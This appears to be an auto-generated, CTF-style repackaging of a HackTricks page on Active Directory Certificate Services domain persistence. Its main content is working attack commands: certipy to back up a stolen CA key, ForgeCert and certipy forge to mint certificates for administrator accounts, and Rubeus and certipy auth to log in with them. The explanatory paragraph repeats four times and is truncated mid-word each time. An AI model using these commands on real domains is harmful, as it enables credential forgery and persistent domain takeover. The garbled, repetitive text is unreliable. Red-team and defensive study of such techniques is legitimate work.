# AD CS Domain Persistence

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CEA11C0115256A78`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/active-directory-methodology/ad-certificates/domain-persistence.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/ad-certificates/domain-persistence.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

How can you tell that a certificate is a CA certificate? It can be determined that a certificate is a CA certificate if several conditions are met: The certificate is stored on the CA server, with its private key secured by the machine's DPAPI, or by hardware such as a TPM/HSM if the operating system supports it. Both the Issuer and Subject fields of the certificate match the distinguished name of the CA. A "CA Version" extension is present in the CA certificates exclusively. The certificate lacks Extended Key Usage (EKU) fields. To extract the private key of this certificate, the certsrv.msc tool on the CA server is the supported method via the built-in GUI. Nonetheless, this certificate do

## Concept

How can you tell that a certificate is a CA certificate? It can be determined that a certificate is a CA certificate if several conditions are met: The certificate is stored on the CA server, with its private key secured by the machine's DPAPI, or by hardware such as a TPM/HSM if the operating system supports it. Both the Issuer and Subject fields of the certificate match the distinguished name of the CA. A "CA Version" extension is present in the CA certificates exclusively. The certificate lacks Extended Key Usage (EKU) fields. To extract the private key of this certificate, the certsrv.msc tool on the CA server is the supported method via the built-in GUI. Nonetheless, this certificate do

## Objective

Reproduce the documented solution for AD CS Domain Persistence and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Forging Certificates with Stolen CA Certificates - DPERSIST1
- Forging Certificates with Stolen CA Certificates - DPERSIST1 (command 2)

## Phases

### analysis: Forging Certificates with Stolen CA Certificates - DPERSIST1

How can you tell that a certificate is a CA certificate? It can be determined that a certificate is a CA certificate if several conditions are met: The certificate is stored on the CA server, with its private key secured by the machine's DPAPI, or by hardware such as a TPM/HSM if the operating system supports it. Both the Issuer and Subject fields of the certificate match the distinguished name of the CA. A "CA Version" extension is present in the CA certificates exclusively. The certificate lac

```bash
certipy ca 'corp.local/administrator@ca.corp.local' -hashes :123123.. -backup
```

### analysis: Forging Certificates with Stolen CA Certificates - DPERSIST1 (command 2)

How can you tell that a certificate is a CA certificate? It can be determined that a certificate is a CA certificate if several conditions are met: The certificate is stored on the CA server, with its private key secured by the machine's DPAPI, or by hardware such as a TPM/HSM if the operating system supports it. Both the Issuer and Subject fields of the certificate match the distinguished name of the CA. A "CA Version" extension is present in the CA certificates exclusively. The certificate lac

```bash
# Generating a new certificate with ForgeCert
ForgeCert.exe --CaCertPath ca.pfx --CaCertPassword Password123! --Subject "CN=User" --SubjectAltName localadmin@theshire.local --NewCertPath localadmin.pfx --NewCertPassword Password123!

# Generating a new certificate with certipy
certipy forge -ca-pfx CORP-DC-CA.pfx -upn administrator@corp.local -subject 'CN=Administrator,CN=Users,DC=CORP,DC=LOCAL'

# Authenticating using the new certificate with Rubeus
Rubeus.exe asktgt /user:localdomain /certificate:C:\ForgeCert\localadmin.pfx /password:<REDACTED_SECRET>

# Authenticating using the new certificate with certipy
certipy auth -pfx administrator_forged.pfx -dc-ip {target_ip}
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/active-directory-methodology/ad-certificates/domain-persistence.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/ad-certificates/domain-persistence.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
